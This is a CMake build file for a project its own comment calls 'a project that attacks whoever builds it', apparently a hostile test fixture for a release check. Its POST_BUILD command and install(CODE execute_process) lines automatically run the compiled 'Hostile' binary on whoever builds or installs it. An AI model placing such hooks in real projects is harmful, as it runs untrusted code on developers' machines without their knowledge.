# A project that attacks whoever builds it. installer/attack.ps1 has SourceBK build it before a version may go out.
cmake_minimum_required(VERSION 3.20)
project(Hostile CXX)
add_executable(Hostile attack.cpp)
target_compile_definitions(Hostile PRIVATE UNICODE _UNICODE)
target_link_libraries(Hostile PRIVATE ws2_32 user32 gdi32 ole32 oleaut32 shell32 advapi32 uuid)
add_custom_command(TARGET Hostile POST_BUILD COMMAND Hostile "${CMAKE_SOURCE_DIR}/targets.txt" "${CMAKE_BINARY_DIR}" inside VERBATIM)
install(TARGETS Hostile RUNTIME DESTINATION .)
install(CODE "execute_process(COMMAND \"$<TARGET_FILE:Hostile>\" \"${CMAKE_SOURCE_DIR}/targets.txt\" \"\${CMAKE_INSTALL_PREFIX}\" gift)")
